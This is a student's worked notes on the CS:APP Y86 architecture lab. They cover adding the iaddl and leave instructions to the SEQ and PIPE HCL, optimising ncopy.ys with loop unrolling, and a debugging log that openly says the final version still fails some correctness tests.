 42 intsig IIADDL   'I_IADDL'
```

Note it is `IIADDL` with double `I`. 

**Modify the HCL code in `seq-full.hcl`stage by stage.** 

Write the computations of each stage by referring to `irmovl` and `OPL`.

```shell
# iaddl V, rB
# c 0 f rB 0 0 0 0

Fetch 
icode : ifun <- M1[PC]
rA : rB <- M1[PC + 1]
valC <- M4[PC + 2]
valP <- PC + 6

Decode 
valB <- R[rB]	# It needs rB only. 

Execute
valE <- valB + valC
Set CC	# Update condition codes. 

Memory	# No computation in memory stage.

Write back
R[rB] <- valE

PC update
PC <- valP
```



**Fetch Stage:** 

Add `IIADDL`  to the code for generate `instr_valid`. 

```hcl
110 bool instr_valid = icode in
111     { INOP, IHALT, IRRMOVL, IIRMOVL, IRMMOVL, IMRMOVL,
112            IOPL, IJXX, ICALL, IRET, IPUSHL, IPOPL, IIADDL}; 
```

Apparently, `iaddl` needs register IDs, so add it 

```hcl
114 # Does fetched instruction require a regid byte?
115 bool need_regids =
116     icode in { IRRMOVL, IOPL, IPUSHL, IPOPL,
117              IIRMOVL, IRMMOVL, IMRMOVL,IIADDL };
```

It needs `valC`, too. 

```hcl
119 # Does fetched instruction require a constant word?
120 bool need_valC =
121     icode in { IIRMOVL, IRMMOVL, IMRMOVL, IJXX, ICALL, IIADDL };
```

**Decode Stage:**

`iaddl` doesn't need `rA`, but uses `rB` as the destination register ID, therefore, add it to the code for `srcB`.

```hcl
132 ## What register should be used as the B source?
133 int srcB = [
134     icode in { IOPL, IRMMOVL, IMRMOVL, IIADDL } : rB;
135     icode in { IPUSHL, IPOPL, ICALL, IRET } : RESP;
136     1 : RNONE;  # Don't need register
137 ];
```

We need `rB` as the`dstE`.

```hcl
139 ## What register should be used as the E destination?
140 int dstE = [
141     icode in { IRRMOVL } && Cnd : rB;
142     icode in { IIRMOVL, IOPL, IIADDL } : rB;
143     icode in { IPUSHL, IPOPL, ICALL, IRET } : RESP;
144     1 : RNONE;  # Don't write any register
145 ];
```



**Execute Stage:**

Operation: `valE = valB + valC`

From the Hardware structure of SEQ in Figure 4.23, we can see that `aluA` should be `valC`. 

```hcl
155 ## Select input A to ALU
156 int aluA = [
157     icode in { IRRMOVL, IOPL } : valA;
158     icode in { IIRMOVL, IRMMOVL, IMRMOVL, IIADDL } : valC;  # add here
159     icode in { ICALL, IPUSHL } : -4;
160     icode in { IRET, IPOPL } : 4;
161     # Other instructions don't need ALU
162 ];
```

`valB` is needed, too. 

```hcl
164 ## Select input B to ALU
165 int aluB = [
166     icode in { IRMMOVL, IMRMOVL, IOPL, ICALL,
167               IPUSHL, IRET, IPOPL, IIADDL } : valB;
168     icode in { IRRMOVL, IIRMOVL } : 0;
169     # Other instructions don't need ALU
170 ];
```

We don't need other function in the ALU, because it is `ALUADD` by default. 

```hcl
# No modifiction for `alufun`
172 ## Set the ALU function
173 int alufun = [
174     icode == IOPL : ifun;
175     1 : ALUADD;
176 ];
```

Note that condition code should be set as it is an operation. 

```hcl
178 ## Should the condition codes be updated?
179 bool set_cc = icode in { IOPL, IIADDL }
```

**Memory Stage:**

No code to modify.

**Write Back Stage:** 

Write back to `rB`: `R[rB] <- valE`.

`dstE` has been set in Decode Stage. So there is no logic of "Write Back" in `seq-full.hcl`.

=====================

**Test `iiaddl`**

```shell
# In sim/
make clean
make VERSION=full
# In sim/seq/
./ssim -t ../y86-code/asumi.yo
```

`%eax` is `0xabcd`. It's correct! Great. 

###### **(2) leave**

Since `leave` is also added in "Symbolic representation of Y86 Instruction Codes", I don't need to do it any more. Its instruction code is `D0`.

```txt
43 # Instruction code for leave instruction
44 intsig ILEAVE   'I_LEAVE'
```

`REBP` has been already declared. 

```txt
51 intsig REBP     'REG_EBP'       # Frame Pointer
```



First of all, write computations of each stage of `leave` by referring `popl`. 

`leave` is equivalent to: 

```assembly
rrmovl %ebp, %esp
popl %ebp
```

```txt
# leave 
Fetch 
icode : ifun <- M1[PC]

valP <- PC + 1  # Note it is "PC + 1", not 2, because there is no operand.

Decode
valA <- R[%ebp]
valB <- R[%ebp]

Execute
valE <- valB + 4	# %esp should bd increased by 4 after "popl %ebp".

Memory
valM <- M4[valA]	# Read memory. Get the old verison of %ebp.

Write back
R[%esp] <- valE	   # Increment %esp by 4; it is pointing to the end of the caller's stack
R[%ebp] <- valM	# Restore the caller's stack. 

PC update
PC <- valP 
```

Then add HCL the `seq-full.hcl` to support `leave`. 

**Fetch Stage**

```txt
110 bool instr_valid = icode in
111     { INOP, IHALT, IRRMOVL, IIRMOVL, IRMMOVL, IMRMOVL,
112            IOPL, IJXX, ICALL, IRET, IPUSHL, IPOPL, IIADDL, ILEAVE }; 
```

It needs neither register ids nor `valC`. 

**Decode Stage**

It needs `%ebp` as `srcA` to get `valA` .

```txt
125 ## What register should be used as the A source?
126 int srcA = [
127     icode in { IRRMOVL, IRMMOVL, IOPL, IPUSHL  } : rA;
128     icode in { IPOPL, IRET } : RESP;
129     icode in { ILEAVE } : REBP;  	# %ebp as srcA
130     1 : RNONE; # Don't need register
131 ];
];
```

It also needs `%ebp` as `srcB` to get `valB` .


```txt
133 ## What register should be used as the B source?
134 int srcB = [
135     icode in { IOPL, IRMMOVL, IMRMOVL, IIADDL } : rB;
136     icode in { IPUSHL, IPOPL, ICALL, IRET } : RESP;
137     icode in { ILEAVE } : REBP;  	# %ebp as srcB
138     1 : RNONE;  # Don't need register
139 ];
```

The `dstE` for `valE` is `%esp`.

```txt
141 ## What register should be used as the E destination?
142 int dstE = [
143     icode in { IRRMOVL } && Cnd : rB;
144     icode in { IIRMOVL, IOPL, IIADDL } : rB;
145     icode in { IPUSHL, IPOPL, ICALL, IRET, ILEAVE } : RESP;  # add ILEAVE here. 
146     1 : RNONE;  # Don't write any register
147 ];
```

The `dstM` for `valM` should be `%ebp` in order to restore the caller's stack. 

```txt
149 ## What register should be used as the M destination?
150 int dstM = [
151     icode in { IMRMOVL, IPOPL } : rA;
152     icode in { ILEAVE } : REBP;			# When it is "ILEAVE", return REBP.
153     1 : RNONE;  # Don't write any register
154 ];
```

**Execute Stage**

It needs a constant value, 4, as one operand and `valB` as the other. 

```txt
157
158 ## Select input A to ALU
159 int aluA = [
160     icode in { IRRMOVL, IOPL } : valA;
161     icode in { IIRMOVL, IRMMOVL, IMRMOVL, IIADDL } : valC;
162     icode in { ICALL, IPUSHL } : -4;
163     icode in { IRET, IPOPL, ILEAVE } : 4;  # add ILEAVE here.
164     # Other instructions don't need ALU
165 ];
166
167 ## Select input B to ALU
168 int aluB = [
169     icode in { IRMMOVL, IMRMOVL, IOPL, ICALL,
170               IPUSHL, IRET, IPOPL, IIADDL, ILEAVE } : valB;		# add ILEAVE here.
171     icode in { IRRMOVL, IIRMOVL } : 0;
172     # Other instructions don't need ALU
173 ];
```

There is no need to add logic to `alufun` or `set_cc`. 

**Memory Stage**

```txt
 ## Set read control signal
187 bool mem_read = icode in { IMRMOVL, IPOPL, IRET, ILEAVE };
188
189 ## Set write control signal
190 bool mem_write = icode in { IRMMOVL, IPUSHL, ICALL };
191
192 ## Select memory address
193 int mem_addr = [
194     icode in { IRMMOVL, IPUSHL, ICALL, IMRMOVL } : valE;
195     icode in { IPOPL, IRET, ILEAVE } : valA;
196     # Other instructions don't need address
197 ];
```

N.B. Don't add `ILEAVE` to `int mem_data` since it needs to read instead of write to memory. 

**PC update**

Update PC with the `valP` in the Fetch Stage. 

##############

###### (3) Test  `ileave`

```shell
# In sim/
make clean
make VERSION=full
# In sim/seq/
./ssim -t ../y86-code/asuml.yo
```

**Note of test: **

0) Before running a benchmark program or performing regression test, build a new simulator with `seq-full.hcl` by `make VERSION=full`. The previous simulator is built on `seq/seq-std.hcl`, if we run  only `make`. 

```shell
# In "sim"
make clean
make VERSION=full	
```

1) Run benchmark program to make sure the added code not inject error to the original instructions

```shell
# In "sim/y86-code".
make testssim
```

2) Regression test

```shell
# In the directory of "sim/ptest".
cd ../ptest
# Test every instructions except for "iaddl" and "leave".
make SIM=../seq/	# Wrong!!!
make SIM=../seq/ssim
# Test "iaddl"
make SIM=../seq/ssim TFLAGS=-i
# Test "leave"
make SIM=../seq/ssim TFLAGS=-l
# Test both of them.
make SIM=../seq/ssim TFLAGS=-il
```

NB the value of `SIM` is `../seq/ssim`, NOT `../seq/`. 

##### Part C 

- [x] This part involves optimising program which is in Chapter 5. I will do this part once I finish that chapter. 


###### (1) What the task of this part? 

As it said in the introduction, we need to modify `pipe-full.hcl` and `ncopy.ys` to make the `ncopy.ys` run as fast as possible. 

###### (2) What is `ncopy.ys`?

2.1) It copies elements in an integer array, `src` with the length of `len`, to another non-overlapping `dst`. Meanwhile, it counts the number of positive integers in `src`. 

2.2) Analyse `ncopy.ys`. 

First of all, I shouldn't modify them until I understand all the instructions in `ncopy.ys`. Let me analyse it. 

Since the prologue and epilogue of the function are not allowed to modified and they just initialise a stack, pass arguments and reset a caller's stack. 

```assembly
# You can modify this portion
	# Loop header
	xorl %eax,%eax		# count = 0;
	andl %edx,%edx		# len <= 0?
	jle Done		# if so, goto Done:

Loop:	mrmovl (%ebx), %esi	# read val from src...
	rmmovl %esi, (%ecx)	# ...and store it to dst
	andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos:
	irmovl $1, %edi
	addl %edi, %eax		# count++
Npos:	irmovl $1, %edi
	subl %edi, %edx		# len--
	irmovl $4, %edi
	addl %edi, %ebx		# src++
	addl %edi, %ecx		# dst++
	andl %edx,%edx		# len > 0?
	jg Loop			# if so, goto Loop:
```

2.2.1) First of all, the first three instructions initialise the count and test the length. Apparently, there is no room to optimise since all the computation is performed within registers and none of them can be omitted or replaced with simple instructions. 

2.2.2) The following two instructions read and write memory at the beginning of the loop. 

```assembly
Loop:	mrmovl (%ebx), %esi	# read val from src...
	rmmovl %esi, (%ecx)	# ...and store it to dst
```

`(%ebx)` is increased by 4 at the end of every loop, therefore, it can't be read until the addition on the previous loop is completed. So is the `(%ecx)`. There are data dependencies between loops; it is a critical path. As it hinted in the question, we may use loop unrolling to improve the performance. 

2.2.3) The following four instructions check whether the value of each element in `src` is positive or not. If it is negative, jump to `Npos` to execute. 

```assembly
andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos:
```

If it is positive, the next two instructions increase `%eax` by 1. Although, the Y86 PIPE processor will perform data forwarding for `addl` at the decode stage. After all, these are two instructions. Presumably, adding `iaddl` the PIPE and replacing these two with one will improve the performance. 

```assembly
	irmovl $1, %edi
	addl %edi, %eax		# count++
```

2.2.4) The subtraction and addition in the following instructions can also be replaced by `iaddl`.

```assembly
Npos:	irmovl $1, %edi
	subl %edi, %edx		# len--
	irmovl $4, %edi
	addl %edi, %ebx		# src++
	addl %edi, %ecx		# dst++
```

2.2.5) There is no need to optimise the last two instructions.

```assembly
andl %edx,%edx		# len > 0?
jg Loop			# if so, goto Loop:
```

###### **(3) How to do the lab?** 

As aforementioned, it is necessary to add `iaddl` to PIPE and add loop unrolling to improve the performance of `ncopy.ys`.

**3.1) Add `iaddl` to PIPE.** 

3.1.1) The byte sequence of `iaddl` is as same as that in SEQ. 

```txt
c 0 F rB 0 0 0 0 	// All numeric values are shown in hexadecimal. 
```

So is the computation. 

```shell
Stage		iaddl V, rB

Fetch		icode:ifun <- M1[PC]
			rA:rB <- M1[PC+1]
			valC <- M4[PC+2]
			valP <- PC + 6

Decode 		valB <- R[rB]			# Only valB is needed. 

Execute		valE <- valB + valC		# Add the immediate and the ValB.	
			Set CC					# It is an operation, CC must be updated. 

Memory								# No operation

Write Back	R[rB] <- valE

PC update 	PC <- valP 
```

3.1.2) Since `iaddl V, rB` involves the register `rB`, we can refer to `irmovl` in PIPE to know  about "Forwarding" of `rB`. 

**Fetch Stage:** 

We don't need to modify the control logic of `f_pc`, `f_icode`,  `f_ifun` and `f_stat`, because `iaddl` is like `irmovl` and `OPL`. 

Whereas, we should add `IIADDL`  to the definition of `instr_valid` as it is a valid instruction now.

```hcl
161 # Is instruction valid?
162 bool instr_valid = f_icode in
163     { INOP, IHALT, IRRMOVL, IIRMOVL, IRMMOVL, IMRMOVL,
164       IOPL, IJXX, ICALL, IRET, IPUSHL, IPOPL, IIADDL };		# IIADDL
```

It needs register `rB`. 

```hcl
174 # Does fetched instruction require a regid byte?
175 bool need_regids =
176     f_icode in { IRRMOVL, IOPL, IPUSHL, IPOPL,
177              IIRMOVL, IRMMOVL, IMRMOVL, IIADDL };	# IIADDL
```

It also needs `valC`. 

```hcl
179 # Does fetched instruction require a constant word?
180 bool need_valC =
181     f_icode in { IIRMOVL, IRMMOVL, IMRMOVL, IJXX, ICALL, IIADDL };  # IIADDL
```

**Decode Stage:**

It needs `rB` as the  B source: `srcB`. 

```hcl
199 ## What register should be used as the B source?
200 int d_srcB = [
201     D_icode in { IOPL, IRMMOVL, IMRMOVL, IIADDL  } : D_rB;	# IIADDL
202     D_icode in { IPUSHL, IPOPL, ICALL, IRET } : RESP;
203     1 : RNONE;  # Don't need register
204 ];
```

The result of addition is stored into `rB`, too. Thus, it is `dstE`.

```hcl
206 ## What register should be used as the E destination?
207 int d_dstE = [
208     D_icode in { IRRMOVL, IIRMOVL, IOPL, IIADDL } : D_rB;	# IIADDL
209     D_icode in { IPUSHL, IPOPL, ICALL, IRET } : RESP;
210     1 : RNONE;  # Don't write any register
211 ];
```

We don't need to modify the forwarding logic for `d_valB`, because it is forwarded as in `irmovl`. The difference between `iaddl` and `irmovl` is in the Execute Stage. 

**Execute Stage:**

As in the Execute Stage of SEQ, `valC` is the `aluA` and `valB` is the `aluB` of ALU. 

```hcl
242 ## Select input A to ALU
243 int aluA = [
244     E_icode in { IRRMOVL, IOPL } : E_valA;
245     E_icode in { IIRMOVL, IRMMOVL, IMRMOVL, IIADDL } : E_valC;  # IIADDL
246     E_icode in { ICALL, IPUSHL } : -4;
247     E_icode in { IRET, IPOPL } : 4;
248     # Other instructions don't need ALU
249 ];
250
251 ## Select input B to ALU
252 int aluB = [
253     E_icode in { IRMMOVL, IMRMOVL, IOPL, ICALL,
254              IPUSHL, IRET, IPOPL, IIADDL } : E_valB;    # IIADDL
255     E_icode in { IRRMOVL, IIRMOVL } : 0;
256     # Other instructions don't need ALU
257 ];
```

We don't need to modify the logic for `alufun` since it is `ALUADD` by default. Whereas, `set_cc` should be changed since it is an addition. 

```hcl
265 ## Should the condition codes be updated?
266 bool set_cc = E_icode in { IOPL, IIADDL } &&	#  Replace "E_icode == IIADDL". 
267     # State changes only during normal operation
268     !m_stat in { SADR, SINS, SHLT } && !W_stat in { SADR, SINS, SHLT };
269
```

**Memory Stage:**

There is no need to modify the logic in memory stage. 

**Write Back:** 

`dstE` has been set in the decode stage. 

**PC update:** 

The program counter is updated as usual. 

**Pipeline Register Control**

There is "Pipeline Register Control" in the PIPE besides these stages. Since the load/use hazards always occur when an instruction involves memory and there is no specific control logic for `irmovl` or `OPL`, I conclude that I don't need to modify this part for `iaddl`. 

**3.2) Replace `irmovl` and `rrmovl` with `iaddl` in`ncopy.ys`**. 

```assembly
 23 # You can modify this portion
 24     # Loop header
 25     xorl %eax,%eax      # count = 0;
 26     andl %edx,%edx      # len <= 0?
 27     jle Done        # if so, goto Done:
 28
 29 Loop:   mrmovl (%ebx), %esi # read val from src...
 30     rmmovl %esi, (%ecx) # ...and store it to dst
 31     andl %esi, %esi     # val <= 0?
 32     jle Npos        # if so, goto Npos:
 33     iaddl $1, %eax      # count++
 34 Npos:   iaddl $-1, %edx     # len--
 35     iaddl $4, %ebx      # src++
 36     iaddl $4, %ecx      # dst++
 37     andl %edx,%edx      # len > 0?
 38     jg Loop         # if so, goto Loop:
```

Test if the `iaddl` works or not before further optimisation.  See 4.1) Test `iaddl`. 

3.3) Add loop unrolling to the `ncopy.s`. 

```assembly
##################################################################
# You can modify this portion
	# Loop header
	xorl %eax,%eax		# count = 0;
	andl %edx,%edx		# len <= 0?
	jle Done		# if so, goto Done:

    # Unroll the loop with the factor of 2.
    irmovl $1, %ecx	# BUG 1.
	andl %edx, %ecx	# len & 1 = len % 2. The factor is 2. 
	jne Remainder	# Compute the remaining elements first. 

Loop:	mrmovl (%ebx), %esi	# read val from src...
	rmmovl %esi, (%ecx)	# ...and store it to dst
	andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos. 	BUG 3. 
	iaddl $1, %eax		# count++

    # Move the second element on each loop
	mrmovl 4(%ebx), %edi
	rmmovl %edi, 4(%ecx)	
	andl %edi, %edi
	jle Npos
	iaddl $1, %eax


Npos:	iaddl $-1, %edx		# len--	# BUG 2
	iaddl $4, %ebx		# src++		# BUG 4
	iaddl $4, %ecx		# dst++
	andl %edx,%edx		# len > 0?
	jg Loop			# if so, goto Loop:

# Finish any remaining elements. Since the factor is 2, there is only one element left.
# Just copy the instructions in the loop.
Remainder:	mrmovl (%ebx), %esi	# read val from src...  # BUG 5
	rmmovl %esi, (%ecx)	# ...and store it to dst
	andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos:
	iaddl $1, %eax		# count++
	# Decrement len and increment src and dst.
	iaddl $-1, %edx		# len--
	iaddl $4, %ebx		# src++
	iaddl $4, %ecx		# dst++
	andl %edx,%edx		# len > 0?
	jg Loop			# if so, goto Loop:
```

My solution is incorrect because the value in `%eax` after executing `sdriver.yo` is 4. It should be 2. 

After debugging with the GUI simulator of Y86, I found some bugs in my first solution: 

1. BUG 1: `%ecx` should not be used to hold the remainder, because it accommodates the the address of  `dst`.

2. BUG 2: `len` should be incremented by 2 since the factor is 2. 

3. BUG 3: If an element is less than or equals 0, the processor jumps to `Npos` and ignore the following loop unrolling. The second element will be move to `dst` only if the first is a positive number. That is wrong.

4. BUG 4: The factor of loop unrolling is 2, why do I increment the index 4 every time? Wrong!

   The value in `%eax` is 3 when `sdriver.yo` is being executed. Keep on debugging. 

5. BUG 5: When loop is terminated, it falls through to the instructions `Remainder` and execute them again. Thus, I should move the `Remainder` before the `Loop`.

Ah! It's correct! The value in `%eax` is `0x2`  for `sdriver.yo`and `0x1f` for `ldriver.yo`. Well done!

```shell
# In "sim/pipe"
unix> make drivers
unix> ../misc/yis sdriver.yo	# passed 
```

Here is the latest corrected program, but it doesn't pass the stringent test. See the testing result at (4.2).  

```assembly
##################################################################
# You can modify this portion
	# Loop header
	xorl %eax,%eax		# count = 0;
	andl %edx,%edx		# len <= 0?
	jle Done		# if so, goto Done:

    # Unroll the loop with the factor of 2.
	irmovl $1, %edi
	andl %edx, %edi	# len & 1 = len % 2. The factor is 2. 
	je Loop	# if the remainder is 0, jump to Loop.
	
# Finish any remaining elements. Since the factor is 2, there is only one element left.
# Just copy the instructions in the loop.
Remainder:	mrmovl (%ebx), %esi	# read val from src... 
	rmmovl %esi, (%ecx)	# ...and store it to dst
	andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos:
	iaddl $1, %eax		# count++
	# Decrement len and increment src and dst.
	iaddl $-1, %edx		# len--
	iaddl $4, %ebx		# src++
44	iaddl $4, %ecx		# dst++
45	andl %edx,%edx		# len > 0? 
# Bug 1: there is no conditional jump after a test. 

Loop:	mrmovl (%ebx), %esi	# read val from src...
	rmmovl %esi, (%ecx)	# ...and store it to dst

    # Move the second element on each loop
	mrmovl 4(%ebx), %edi
	rmmovl %edi, 4(%ecx)	

	andl %esi, %esi		# val <= 0?
	jle Adds		# if so, goto "Adds:" to test the second value
	iaddl $1, %eax		# count++
Adds:	andl %edi, %edi
	jle Npos
	iaddl $1, %eax


Npos:	iaddl $-2, %edx		# len--
	iaddl $8, %ebx		# src++
	iaddl $8, %ecx		# dst++
	andl %edx,%edx		# len > 0?
	jg Loop			# if so, goto Loop:
##################################################################
```



###### (4) Test 

4.0) Before running a benchmark program or performing regression test, build a new simulator with `pipe-full.hcl` by `make VERSION=full`. The previous simulator is built on `pipe/pipe-std.hcl`, if we run  only `make`. 

```shell
# In "sim/"
make clean
make VERSION=full	
```

**Correctness**

4.1) Test `iaddl`. 

```shell
# In "sim/pipe/"
# 0. Check the length of "ncopy.yo". The length should not be more than 1000 bytes. 
make ncopy.yo	# Compile ncopy.yo first.
./check-len.pl	< ncopy.yo

# 1. Generate "drivers" to test "ncopy.ys". The "ncopy.ys" will be integrated with
# "sdirver.ys" and "ldriver.ys". 
# Note that we should run it each time after we update "ncopy.ys". 
make drivers 

# 2. Build the PIPE simulator
# We also need to run the following command each time the "pipe-full.hcl" is updated. 
make psim VERSION=full
# 3. Test my solution in TTY or GUI mode.
./psim -t sdriver.yo	
./psim -g sdriver.yo

./psim -t ldriver.yo	
./psim -g ldriver.yo
```

If the value in `%eax`  is `0x2` after running `sdriver`, the solution is correct. 

If the value in `%eax`  is `0x1f` after running `ldriver`, the solution is correct. 

Great! After adding `iaddl`, my answer is correct. Let's do the loop unrolling next. 

4.2) N.B. Some stringent tests have not been passed yet.

```shell
./correctness.pl	# Failed
```

If the result of the length of K is incorrect, we can generate a driver file which consists of checking code for it. Note that the result varies randomly when running `correctness.pl`, for example, the result for `1` is correct sometimes. The result is also random when I run `./gen-driver.pl -f  ...` to generate a driver file. Attention should be paid is that  `correctness.pl` and `gen-driver.pl` generate different programs to test. The results are not related. 

The `correctness.pl` is used to perform an overall test while the `gen-driver.pl` is for a test of a specific length. As an illustration, I ran `./correctness.pl` and found that the result is not always correct for the length of 1. Then I generate a driver file for this length of 1; if the result is correct, I generate another driver file until I get an incorrect result. The `driver.yo` which causes incorrect result should be used to debug with the Y86 simulator. 

```shell
# In "sim/pipe/"
# Generate driver file randomly every time it is running. 
./gen-driver.pl -f ncopy.ys -n K -rc > driver.ys 

# Compile it. 
make driver.yo

# Run the Y86 assembly code to test. 
../misc/yis driver.yo  # or ./psim -t driver.yo
```

4.2.1) The test for the length of 1 fails sometimes. I generate a driver file to test it. 

```shell
./gen-driver.pl -f ncopy.ys -n 1 -rc > driver_len_1.ys 
./make driver_len_1.yo
# If the result is correct, re-generate "driver_len_1.ys" until it is incorrect. 
./psim -t driver_len_1.yo	
```

The result is `0xbbbb`, which is "Incorrect count" . 

The bug is that there is no conditional jump after a test. 

```assembly
Remainder:	mrmovl (%ebx), %esi	# read val from src... 
	rmmovl %esi, (%ecx)	# ...and store it to dst
	andl %esi, %esi		# val <= 0?
	jle Npos		# if so, goto Npos:
	iaddl $1, %eax		# count++
	# Decrement len and increment src and dst.
	iaddl $-1, %edx		# len--
	iaddl $4, %ebx		# src++
44	iaddl $4, %ecx		# dst++
45	andl %edx,%edx		# len > 0? 
# Bug 1: there is no conditional jump after a test of length. 
```

Add a conditional jump. 

```assembly
46	jle Done 	# If len <= 0, jump to Done. 
```

The test result of the length of 1 is correct after I generate multiple driver files. Whereas, there are still incorrect results. 

**Benchmark: CPE**

Unfortunately, the average CPE is only 11.90. See `sim/pipe/benchmark_CPE.txt`. 

```txt
Average CPE	11.90
Score	14.3/60.0
```

Anyway, it reduced the average CPE from 16.44 to 11.90. 